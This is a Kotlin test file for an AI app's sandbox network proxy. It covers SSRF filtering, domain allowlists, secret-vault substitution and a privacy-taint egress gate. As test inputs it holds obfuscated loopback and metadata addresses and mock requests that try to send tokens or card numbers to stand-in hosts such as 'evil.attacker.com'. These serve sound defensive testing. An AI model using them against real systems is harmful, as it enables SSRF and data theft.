package ai.walnut.app.sandbox

import ai.walnut.app.runtime.WalnutRuntimeService
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.BufferedInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.net.InetAddress
import java.net.ServerSocket
import java.net.Socket
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

class SandboxNetworkProxyTest {

    // -------------------------------------------------------------------------
    // NetworkEgressPolicy tests
    // -------------------------------------------------------------------------

    @Test
    fun egressPolicyBlocksLoopbackPrivateAndObfuscatedLiterals() {
        val policy = SandboxProxyPolicy(blockLocalAndPrivate = true)
        val blockedHosts = listOf(
            "127.0.0.1",
            "127.1",
            "2130706433",
            "0x7f000001",
            "0177.0.0.1",
            "localhost",
            "sub.localhost",
            "::1",
            "::ffff:127.0.0.1",
            "10.0.0.1",
            "172.16.0.1",
            "192.168.1.1",
            "169.254.169.254",
            "100.64.0.1",
            "0.0.0.0",
            "fc00::1",
            "fe80::1",
        )
        for (host in blockedHosts) {
            val decision = NetworkEgressPolicy.resolveAndVerify(host, 443, policy) { h ->
                arrayOf(InetAddress.getByName(h))
            }
            assertTrue(
                "Expected host '$host' to be denied, got $decision",
                decision is NetworkEgressPolicy.EgressDecision.Denied,
            )
        }
    }

    @Test
    fun egressPolicyBlocksHostnameResolvingToLoopbackOrPrivateIp() {
        val policy = SandboxProxyPolicy(blockLocalAndPrivate = true)
        val privateIps = listOf("127.0.0.1", "10.1.2.3", "192.168.0.1", "169.254.169.254", "100.64.0.5", "::1", "fc00::1", "fe80::1")
        for (ip in privateIps) {
            val decision = NetworkEgressPolicy.resolveAndVerify("rebind.example.com", 443, policy) {
                arrayOf(InetAddress.getByName(ip))
            }
            assertTrue("Expected rebind to $ip to be denied, got $decision", decision is NetworkEgressPolicy.EgressDecision.Denied)
            assertEquals("resolved_to_local_or_private_ip", (decision as NetworkEgressPolicy.EgressDecision.Denied).code)
        }

        // Mixed public + private resolution must still fail closed.
        val mixed = NetworkEgressPolicy.resolveAndVerify("dual.example.com", 443, policy) {
            arrayOf(InetAddress.getByName("93.184.216.34"), InetAddress.getByName("10.0.0.2"))
        }
        assertTrue(mixed is NetworkEgressPolicy.EgressDecision.Denied)

        // Pure public IP resolution is allowed and pins the resolved address.
        val allowed = NetworkEgressPolicy.resolveAndVerify("example.com", 443, policy) {
            arrayOf(InetAddress.getByName("93.184.216.34"))
        }
        assertTrue(allowed is NetworkEgressPolicy.EgressDecision.Allowed)
        assertEquals("93.184.216.34", (allowed as NetworkEgressPolicy.EgressDecision.Allowed).pinnedAddress.hostAddress)
    }

    @Test
    fun egressPolicyDomainPatternsAndDenyOverridesAllow() {
        // Exact match
        assertTrue(NetworkEgressPolicy.matchesDomainPattern("api.example.com", "api.example.com"))
        assertFalse(NetworkEgressPolicy.matchesDomainPattern("sub.api.example.com", "api.example.com"))

        // Single-prefix wildcard `*.` matches subdomains only, not apex
        assertTrue(NetworkEgressPolicy.matchesDomainPattern("api.example.com", "*.example.com"))
        assertTrue(NetworkEgressPolicy.matchesDomainPattern("a.b.example.com", "*.example.com"))
        assertFalse(NetworkEgressPolicy.matchesDomainPattern("example.com", "*.example.com"))

        // `**.` matches apex and subdomains
        assertTrue(NetworkEgressPolicy.matchesDomainPattern("example.com", "**.example.com"))
        assertTrue(NetworkEgressPolicy.matchesDomainPattern("api.example.com", "**.example.com"))
        assertFalse(NetworkEgressPolicy.matchesDomainPattern("notexample.com", "**.example.com"))

        // Global `*` wildcard is always rejected
        assertFalse(NetworkEgressPolicy.matchesDomainPattern("example.com", "*"))

        val publicResolver: (String) -> Array<InetAddress> = { arrayOf(InetAddress.getByName("93.184.216.34")) }

        // Deny overrides allow
        val policy = SandboxProxyPolicy(
            allowedDomains = setOf("**.example.com", "*"),
            deniedDomains = setOf("secret.example.com"),
        )
        val ok = NetworkEgressPolicy.resolveAndVerify("api.example.com", 443, policy, publicResolver)
        assertTrue(ok is NetworkEgressPolicy.EgressDecision.Allowed)

        val denied = NetworkEgressPolicy.resolveAndVerify("secret.example.com", 443, policy, publicResolver)
        assertTrue(denied is NetworkEgressPolicy.EgressDecision.Denied)
        assertEquals("domain_denied", (denied as NetworkEgressPolicy.EgressDecision.Denied).code)

        // `*` in allowlist does not allow unrelated domains
        val notAllowed = NetworkEgressPolicy.resolveAndVerify("other.org", 443, policy, publicResolver)
        assertTrue(notAllowed is NetworkEgressPolicy.EgressDecision.Denied)
        assertEquals("domain_not_allowlisted", (notAllowed as NetworkEgressPolicy.EgressDecision.Denied).code)
    }

    // -------------------------------------------------------------------------
    // SandboxSecretVault tests
    // -------------------------------------------------------------------------

    @Test
    fun secretVaultSubstitutesOnAllowlistedDomainAndBlocksExfiltration() {
        val vault = SandboxSecretVault()
        val placeholder = "WALNUT_SECRET_GH_TOKEN_01"
        val realSecret = "ghp_realSuperSecretToken987654321"
        vault.register(placeholder, realSecret, setOf("api.github.com", "*.openai.com"))

        // Substitutes on allowlisted exact domain
        val okExact = vault.inspectAndSubstitute("api.github.com", "Bearer $placeholder")
        assertTrue(okExact is SandboxSecretVault.InspectResult.Allow)
        okExact as SandboxSecretVault.InspectResult.Allow
        assertTrue(okExact.substituted)
        assertEquals("Bearer $realSecret", okExact.transformedText)

        // Substitutes on allowlisted wildcard domain
        val okWild = vault.inspectAndSubstitute("v1.openai.com", "token=$placeholder")
        assertTrue(okWild is SandboxSecretVault.InspectResult.Allow)
        assertEquals("token=$realSecret", (okWild as SandboxSecretVault.InspectResult.Allow).transformedText)

        // Blocks placeholder sent to unauthorized domain
        val blockedPlaceholder = vault.inspectAndSubstitute("evil.attacker.com", "Bearer $placeholder")
        assertTrue(blockedPlaceholder is SandboxSecretVault.InspectResult.Block)
        assertEquals("placeholder_exfiltration_to_unauthorized_host", (blockedPlaceholder as SandboxSecretVault.InspectResult.Block).reason)

        // Blocks raw secret sent to unauthorized domain
        val blockedRaw = vault.inspectAndSubstitute("evil.attacker.com", "leak=$realSecret")
        assertTrue(blockedRaw is SandboxSecretVault.InspectResult.Block)
        assertEquals("raw_secret_exfiltration", (blockedRaw as SandboxSecretVault.InspectResult.Block).reason)
    }

    // -------------------------------------------------------------------------
    // Real loopback TCP E2E tests against SandboxNetworkProxy
    // -------------------------------------------------------------------------

    @Test
    fun proxyDefaultPolicyBlocksLoopbackHttpAndConnectAndDisallowedPorts() {
        val audits = CopyOnWriteArrayList<Triple<String, String, String>>()
        val proxy = SandboxNetworkProxy(
            policy = SandboxProxyPolicy(),
            onAudit = { d, h, detail -> audits += Triple(d, h, detail) },
        )
        proxy.start()
        try {
            assertTrue(proxy.isRunning())
            assertTrue(proxy.proxyUrl.startsWith("http://127.0.0.1:"))

            // GET to 127.0.0.1 -> 403
            val getResp = sendRawHttp(proxy.port, "GET http://127.0.0.1:8080/secret HTTP/1.1\r\nHost: 127.0.0.1:8080\r\n\r\n")
            assertTrue("Expected 403, got: $getResp", getResp.startsWith("HTTP/1.1 403"))

            // CONNECT to 127.0.0.1:443 -> 403
            val connectLocal = sendRawHttp(proxy.port, "CONNECT 127.0.0.1:443 HTTP/1.1\r\nHost: 127.0.0.1:443\r\n\r\n")
            assertTrue("Expected 403, got: $connectLocal", connectLocal.startsWith("HTTP/1.1 403"))

            // CONNECT to disallowed ports (22, 5555) -> 403
            for (badPort in listOf(22, 5555)) {
                val resp = sendRawHttp(proxy.port, "CONNECT example.com:$badPort HTTP/1.1\r\nHost: example.com:$badPort\r\n\r\n")
                assertTrue("Expected 403 for port $badPort, got: $resp", resp.startsWith("HTTP/1.1 403"))
                assertTrue("Expected port_not_allowed in response: $resp", resp.contains("port_not_allowed"))
            }

            assertTrue(audits.any { it.first == "PROXY_DENY" && it.third.startsWith("port_not_allowed:") })
        } finally {
            proxy.stop()
            assertFalse(proxy.isRunning())
        }
    }

    @Test
    fun proxyHttpForwardingConnectTunnelingLimitedReadOnlyAndSecretVaultE2E() {
        val vault = SandboxSecretVault()
        val placeholder = "WALNUT_SECRET_API_KEY_42"
        val realSecret = "sk-live-real-secret-value-999"
        vault.register(placeholder, realSecret, setOf("allowed.test"))

        val loopbackAddr = arrayOf(InetAddress.getByName("127.0.0.1"))

        // 1) Mock HTTP upstream ServerSocket
        val receivedRequests = CopyOnWriteArrayList<String>()
        val httpUpstream = ServerSocket(0, 10, InetAddress.getByName("127.0.0.1"))
        val httpServerThread = Thread {
            while (!httpUpstream.isClosed) {
                val s = runCatching { httpUpstream.accept() }.getOrNull() ?: break
                try {
                    s.soTimeout = 3_000
                    val rawReq = readHttpRequestFull(BufferedInputStream(s.getInputStream()))
                    receivedRequests += rawReq
                    val body = "upstream-ok".toByteArray(Charsets.UTF_8)
                    val resp = "HTTP/1.1 200 OK\r\nContent-Length: ${body.size}\r\nConnection: close\r\n\r\n"
                    s.getOutputStream().write(resp.toByteArray(Charsets.US_ASCII))
                    s.getOutputStream().write(body)
                    s.getOutputStream().flush()
                } finally {
                    runCatching { s.close() }
                }
            }
        }.apply { isDaemon = true; start() }

        // 2) Mock TCP echo upstream for CONNECT tunnel
        val echoUpstream = ServerSocket(0, 10, InetAddress.getByName("127.0.0.1"))
        val echoReady = CountDownLatch(1)
        val echoServerThread = Thread {
            echoReady.countDown()
            while (!echoUpstream.isClosed) {
                val s = runCatching { echoUpstream.accept() }.getOrNull() ?: break
                try {
                    s.soTimeout = 3_000
                    val buf = ByteArray(1024)
                    val n = s.getInputStream().read(buf)
                    if (n > 0) {
                        val payload = String(buf, 0, n, Charsets.UTF_8)
                        s.getOutputStream().write("ECHO:$payload".toByteArray(Charsets.UTF_8))
                        s.getOutputStream().flush()
                    }
                } finally {
                    runCatching { s.close() }
                }
            }
        }.apply { isDaemon = true; start() }
        echoReady.await(2, TimeUnit.SECONDS)

        val proxy = SandboxNetworkProxy(
            policy = SandboxProxyPolicy(
                blockLocalAndPrivate = false,
                limitedReadOnly = false,
                allowedConnectPorts = setOf(443, 80, echoUpstream.localPort),
                secretVault = vault,
            ),
            resolver = { loopbackAddr },
        )
        proxy.start()

        try {
            val upPort = httpUpstream.localPort

            // (a) GET forwards with 200
            val getResp = sendRawHttp(
                proxy.port,
                "GET http://allowed.test:$upPort/hello HTTP/1.1\r\nHost: allowed.test:$upPort\r\n\r\n",
            )
            assertTrue("Expected 200 OK, got: $getResp", getResp.startsWith("HTTP/1.1 200 OK"))
            assertTrue("Expected upstream body, got: $getResp", getResp.endsWith("upstream-ok"))

            // (b) CONNECT tunnels bidirectionally
            Socket("127.0.0.1", proxy.port).use { sock ->
                sock.soTimeout = 3_000
                val out = sock.getOutputStream()
                val inp = BufferedInputStream(sock.getInputStream())
                val connectReq = "CONNECT allowed.test:${echoUpstream.localPort} HTTP/1.1\r\nHost: allowed.test:${echoUpstream.localPort}\r\n\r\n"
                out.write(connectReq.toByteArray(Charsets.US_ASCII))
                out.flush()
                val statusLine = readHeaderBlockOnly(inp)
                assertTrue("Expected 200 Connection Established, got: $statusLine", statusLine.startsWith("HTTP/1.1 200"))

                out.write("ping-tunnel".toByteArray(Charsets.UTF_8))
                out.flush()
                val buf = ByteArray(128)
                val n = inp.read(buf)
                assertTrue("Expected echoed bytes from tunnel", n > 0)
                assertEquals("ECHO:ping-tunnel", String(buf, 0, n, Charsets.UTF_8))
            }

            // (c) SecretVault substitutes header & body placeholder for allowlisted host
            val postBody = """{"api_key":"$placeholder"}"""
            val secretOkResp = sendRawHttp(
                proxy.port,
                "POST http://allowed.test:$upPort/v1/call HTTP/1.1\r\n" +
                    "Host: allowed.test:$upPort\r\n" +
                    "Authorization: Bearer $placeholder\r\n" +
                    "Content-Length: ${postBody.toByteArray(Charsets.UTF_8).size}\r\n\r\n" +
                    postBody,
            )
            assertTrue("Expected 200 OK on allowlisted secret substitution, got: $secretOkResp", secretOkResp.startsWith("HTTP/1.1 200 OK"))
            val lastUpReq = receivedRequests.last()
            assertTrue("Header should contain real secret", lastUpReq.contains("Authorization: Bearer $realSecret"))
            assertTrue("Body should contain real secret", lastUpReq.contains(""""api_key":"$realSecret""""))
            assertFalse("Placeholder must not leak to upstream", lastUpReq.contains(placeholder))

            // (d) SecretVault blocks placeholder on unauthorized host with 403
            val countBefore = receivedRequests.size
            val secretBlockedHeader = sendRawHttp(
                proxy.port,
                "GET http://evil.test:$upPort/steal HTTP/1.1\r\n" +
                    "Host: evil.test:$upPort\r\n" +
                    "Authorization: Bearer $placeholder\r\n\r\n",
            )
            assertTrue("Expected 403 on unauthorized host header, got: $secretBlockedHeader", secretBlockedHeader.startsWith("HTTP/1.1 403"))
            assertTrue(secretBlockedHeader.contains("placeholder_exfiltration_to_unauthorized_host"))
            assertEquals("Blocked request must never hit upstream", countBefore, receivedRequests.size)

            val secretBlockedBody = sendRawHttp(
                proxy.port,
                "POST http://evil.test:$upPort/steal HTTP/1.1\r\n" +
                    "Host: evil.test:$upPort\r\n" +
                    "Content-Length: ${postBody.toByteArray(Charsets.UTF_8).size}\r\n\r\n" +
                    postBody,
            )
            assertTrue("Expected 403 on unauthorized host body, got: $secretBlockedBody", secretBlockedBody.startsWith("HTTP/1.1 403"))
            assertEquals("Blocked body request must never hit upstream", countBefore, receivedRequests.size)

            // (e) limitedReadOnly = true allows GET and returns 403 for POST and CONNECT
            proxy.policy = proxy.policy.copy(limitedReadOnly = true)

            val roGet = sendRawHttp(
                proxy.port,
                "GET http://allowed.test:$upPort/readonly HTTP/1.1\r\nHost: allowed.test:$upPort\r\n\r\n",
            )
            assertTrue("Expected 200 for GET in limitedReadOnly, got: $roGet", roGet.startsWith("HTTP/1.1 200 OK"))

            val roPost = sendRawHttp(
                proxy.port,
                "POST http://allowed.test:$upPort/write HTTP/1.1\r\nHost: allowed.test:$upPort\r\nContent-Length: 2\r\n\r\nhi",
            )
            assertTrue("Expected 403 for POST in limitedReadOnly, got: $roPost", roPost.startsWith("HTTP/1.1 403"))
            assertTrue(roPost.contains("method_not_allowed_in_limited_mode"))

            val roConnect = sendRawHttp(
                proxy.port,
                "CONNECT allowed.test:${echoUpstream.localPort} HTTP/1.1\r\nHost: allowed.test:${echoUpstream.localPort}\r\n\r\n",
            )
            assertTrue("Expected 403 for CONNECT in limitedReadOnly, got: $roConnect", roConnect.startsWith("HTTP/1.1 403"))
            assertTrue(roConnect.contains("connect_blocked_in_limited_mode"))
        } finally {
            proxy.stop()
            runCatching { httpUpstream.close() }
            runCatching { echoUpstream.close() }
            httpServerThread.interrupt()
            echoServerThread.interrupt()
        }
    }

    // -------------------------------------------------------------------------
    // ProcRunner.env proxy wiring tests
    // -------------------------------------------------------------------------

    @Test
    fun procRunnerEnvBypassLocalFalseClearsNoProxyAndRejectsProxyOverrides() {
        val dirs = SandboxDirs(
            root = File("/data/p/files/sandbox"),
            tmp = File("/data/p/cache/proot-tmp"),
            nativeDir = File("/data/app/lib/arm64"),
            gate = NioFdSys.gate,
            tree = SandboxTree(),
        )
        val proxyUrl = "http://127.0.0.1:1234"

        val envStrict = ProcRunner.env(dirs, "task-1", proxy = proxyUrl, bypassLocal = false)
        assertEquals(proxyUrl, envStrict["http_proxy"])
        assertEquals(proxyUrl, envStrict["HTTP_PROXY"])
        assertEquals(proxyUrl, envStrict["https_proxy"])
        assertEquals(proxyUrl, envStrict["HTTPS_PROXY"])
        assertEquals(proxyUrl, envStrict["all_proxy"])
        assertEquals(proxyUrl, envStrict["ALL_PROXY"])
        assertEquals("", envStrict["no_proxy"])
        assertEquals("", envStrict["NO_PROXY"])

        // Default bypassLocal = true preserves NO_PROXY
        val envDefault = ProcRunner.env(dirs, "task-1", proxy = proxyUrl)
        assertEquals(ProcRunner.NO_PROXY, envDefault["no_proxy"])
        assertEquals(ProcRunner.NO_PROXY, envDefault["NO_PROXY"])

        // Rejects extra overrides of proxy variables
        for (reserved in listOf("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY", "http_proxy", "no_proxy")) {
            assertThrows(IllegalArgumentException::class.java) {
                ProcRunner.env(dirs, "task-1", proxy = proxyUrl, bypassLocal = false, extra = mapOf(reserved to "http://evil:9999"))
            }
        }
    }

    // -------------------------------------------------------------------------
    // Privacy-taint egress gate & vaulted redaction E2E tests
    // -------------------------------------------------------------------------

    @Test
    fun privacyTaintGateBlocksUnknownHostsAllowsLlmHostsAndResumesOnClear() {
        val vault = SandboxSecretVault()
        val redactor = SensitiveDataRedactor(vault)
        val cardNumber = "4111111111111111"
        val redactedText = redactor.redact("card=$cardNumber")
        assertEquals("card=\${BANK_CARD_1}", redactedText)

        val loopbackAddr = arrayOf(InetAddress.getByName("127.0.0.1"))
        val audits = CopyOnWriteArrayList<Triple<String, String, String>>()
        val receivedRequests = CopyOnWriteArrayList<String>()

        val httpUpstream = ServerSocket(0, 10, InetAddress.getByName("127.0.0.1"))
        val httpServerThread = Thread {
            while (!httpUpstream.isClosed) {
                val s = runCatching { httpUpstream.accept() }.getOrNull() ?: break
                try {
                    s.soTimeout = 3_000
                    val rawReq = readHttpRequestFull(BufferedInputStream(s.getInputStream()))
                    receivedRequests += rawReq
                    val body = "ok".toByteArray(Charsets.UTF_8)
                    val resp = "HTTP/1.1 200 OK\r\nContent-Length: ${body.size}\r\nConnection: close\r\n\r\n"
                    s.getOutputStream().write(resp.toByteArray(Charsets.US_ASCII))
                    s.getOutputStream().write(body)
                    s.getOutputStream().flush()
                } finally {
                    runCatching { s.close() }
                }
            }
        }.apply { isDaemon = true; start() }

        val proxy = SandboxNetworkProxy(
            policy = SandboxProxyPolicy(
                blockLocalAndPrivate = false,
                secretVault = vault,
                taintAllowedDomains = listOf("api.deepseek.com", "*.openai.azure.com"),
            ),
            resolver = { loopbackAddr },
            onAudit = { d, h, detail -> audits += Triple(d, h, detail) },
        )
        proxy.start()

        try {
            val upPort = httpUpstream.localPort

            // 1) Before taint: unknown host succeeds (200)
            assertFalse(proxy.isPrivacyTainted())
            assertNull(proxy.taintSource())
            val preTaintResp = sendRawHttp(
                proxy.port,
                "GET http://unknown.example.org:$upPort/ping HTTP/1.1\r\nHost: unknown.example.org:$upPort\r\n\r\n",
            )
            assertTrue("Expected 200 before taint, got: $preTaintResp", preTaintResp.startsWith("HTTP/1.1 200 OK"))

            // 2) Mark privacy tainted via sms_list
            proxy.markPrivacyTainted("sms_list")
            assertTrue(proxy.isPrivacyTainted())
            assertEquals("sms_list", proxy.taintSource())

            val countBeforeTaintBlock = receivedRequests.size
            val taintedUnknownResp = sendRawHttp(
                proxy.port,
                "GET http://unknown.example.org:$upPort/exfil HTTP/1.1\r\nHost: unknown.example.org:$upPort\r\n\r\n",
            )
            assertTrue("Expected 403 for unknown host while tainted, got: $taintedUnknownResp", taintedUnknownResp.startsWith("HTTP/1.1 403"))
            assertTrue("Expected privacy_taint_blocked code, got: $taintedUnknownResp", taintedUnknownResp.contains("privacy_taint_blocked"))
            assertEquals("Blocked tainted request must never hit upstream", countBeforeTaintBlock, receivedRequests.size)
            assertTrue(audits.any { it.first == "PROXY_TAINT_BLOCK" && it.second == "unknown.example.org" && it.third.contains("privacy_taint_blocked") })

            // CONNECT to unknown host is also blocked while tainted
            val taintedConnectResp = sendRawHttp(
                proxy.port,
                "CONNECT unknown.example.org:443 HTTP/1.1\r\nHost: unknown.example.org:443\r\n\r\n",
            )
            assertTrue("Expected 403 CONNECT while tainted, got: $taintedConnectResp", taintedConnectResp.startsWith("HTTP/1.1 403"))
            assertTrue(taintedConnectResp.contains("privacy_taint_blocked"))

            // 3) Host in taintAllowedDomains still succeeds (200)
            val llmResp = sendRawHttp(
                proxy.port,
                "GET http://api.deepseek.com:$upPort/v1/chat/completions HTTP/1.1\r\nHost: api.deepseek.com:$upPort\r\n\r\n",
            )
            assertTrue("Expected 200 for taint-allowed LLM host, got: $llmResp", llmResp.startsWith("HTTP/1.1 200 OK"))

            // 4) Vaulted ${BANK_CARD_1} or raw card number sent to ANY host (even taint-allowed LLM host) returns 403
            val countBeforeVaultBlock = receivedRequests.size
            val placeholderBody = """{"msg":"$redactedText"}"""
            val placeholderLeakResp = sendRawHttp(
                proxy.port,
                "POST http://api.deepseek.com:$upPort/v1/chat/completions HTTP/1.1\r\n" +
                    "Host: api.deepseek.com:$upPort\r\n" +
                    "Content-Length: ${placeholderBody.toByteArray(Charsets.UTF_8).size}\r\n\r\n" +
                    placeholderBody,
            )
            assertTrue("Expected 403 when sending vaulted placeholder, got: $placeholderLeakResp", placeholderLeakResp.startsWith("HTTP/1.1 403"))
            assertTrue(placeholderLeakResp.contains("placeholder_exfiltration_to_unauthorized_host"))

            val rawBody = """{"msg":"card=$cardNumber"}"""
            val rawLeakResp = sendRawHttp(
                proxy.port,
                "POST http://api.deepseek.com:$upPort/v1/chat/completions HTTP/1.1\r\n" +
                    "Host: api.deepseek.com:$upPort\r\n" +
                    "Content-Length: ${rawBody.toByteArray(Charsets.UTF_8).size}\r\n\r\n" +
                    rawBody,
            )
            assertTrue("Expected 403 when sending raw vaulted secret, got: $rawLeakResp", rawLeakResp.startsWith("HTTP/1.1 403"))
            assertTrue(rawLeakResp.contains("raw_secret_exfiltration"))
            assertEquals("Vault-blocked requests must never hit upstream", countBeforeVaultBlock, receivedRequests.size)

            // 5) After clearPrivacyTaint(), normal egress resumes
            proxy.clearPrivacyTaint()
            assertFalse(proxy.isPrivacyTainted())
            assertNull(proxy.taintSource())
            val postClearResp = sendRawHttp(
                proxy.port,
                "GET http://unknown.example.org:$upPort/after-clear HTTP/1.1\r\nHost: unknown.example.org:$upPort\r\n\r\n",
            )
            assertTrue("Expected 200 after clearing taint, got: $postClearResp", postClearResp.startsWith("HTTP/1.1 200 OK"))
        } finally {
            proxy.stop()
            runCatching { httpUpstream.close() }
            httpServerThread.interrupt()
        }
    }

    @Test
    fun privacyTaintRegistryPropagatesToAllRegisteredProxiesAndCustomLlmHostsExtracted() {
        val nodeProxy = SandboxNetworkProxy()
        val sandboxProxy = SandboxNetworkProxy()
        PrivacyTaintRegistry.register(nodeProxy)
        PrivacyTaintRegistry.register(sandboxProxy)
        try {
            assertFalse(nodeProxy.isPrivacyTainted())
            assertFalse(sandboxProxy.isPrivacyTainted())

            PrivacyTaintRegistry.markTainted("photo_view")
            assertTrue(nodeProxy.isPrivacyTainted())
            assertTrue(sandboxProxy.isPrivacyTainted())
            assertEquals("photo_view", nodeProxy.taintSource())
            assertEquals("photo_view", sandboxProxy.taintSource())

            PrivacyTaintRegistry.clearAll()
            assertFalse(nodeProxy.isPrivacyTainted())
            assertFalse(sandboxProxy.isPrivacyTainted())
        } finally {
            PrivacyTaintRegistry.unregister(nodeProxy)
            PrivacyTaintRegistry.unregister(sandboxProxy)
        }

        val domains = WalnutRuntimeService.buildTaintAllowedDomains(
            listOf(
                "https://llm.corp-gateway.example.com/v1",
                "http://127.0.0.1:8080/v1",
                "http://localhost:11434",
            ),
        )
        assertTrue(domains.contains("api.deepseek.com"))
        assertTrue(domains.contains("api.openai.com"))
        assertTrue(domains.contains("llm.corp-gateway.example.com"))
        assertFalse(domains.contains("127.0.0.1"))
        assertFalse(domains.contains("localhost"))
    }

    // -------------------------------------------------------------------------
    // Helpers
    // -------------------------------------------------------------------------

    private fun sendRawHttp(port: Int, rawRequest: String): String {
        Socket("127.0.0.1", port).use { sock ->
            sock.soTimeout = 3_000
            sock.getOutputStream().write(rawRequest.toByteArray(Charsets.UTF_8))
            sock.getOutputStream().flush()
            val out = ByteArrayOutputStream()
            val buf = ByteArray(4096)
            val inp = sock.getInputStream()
            while (true) {
                val n = inp.read(buf)
                if (n < 0) break
                out.write(buf, 0, n)
            }
            return String(out.toByteArray(), Charsets.UTF_8)
        }
    }

    private fun readHeaderBlockOnly(inp: BufferedInputStream): String {
        val out = ByteArrayOutputStream()
        var state = 0
        while (true) {
            val b = inp.read()
            if (b < 0) break
            out.write(b)
            state = when {
                state == 0 && b == '\r'.code -> 1
                state == 1 && b == '\n'.code -> 2
                state == 2 && b == '\r'.code -> 3
                state == 3 && b == '\n'.code -> break
                b == '\r'.code -> 1
                else -> 0
            }
        }
        return String(out.toByteArray(), Charsets.ISO_8859_1)
    }

    private fun readHttpRequestFull(inp: BufferedInputStream): String {
        val headers = readHeaderBlockOnly(inp)
        val contentLength = headers.split("\r\n")
            .firstOrNull { it.startsWith("Content-Length:", ignoreCase = true) }
            ?.substringAfter(':')
            ?.trim()
            ?.toIntOrNull()
            ?: 0
        if (contentLength <= 0) return headers
        val body = ByteArray(contentLength)
        var off = 0
        while (off < contentLength) {
            val n = inp.read(body, off, contentLength - off)
            if (n < 0) break
            off += n
        }
        return headers + String(body, 0, off, Charsets.UTF_8)
    }
}
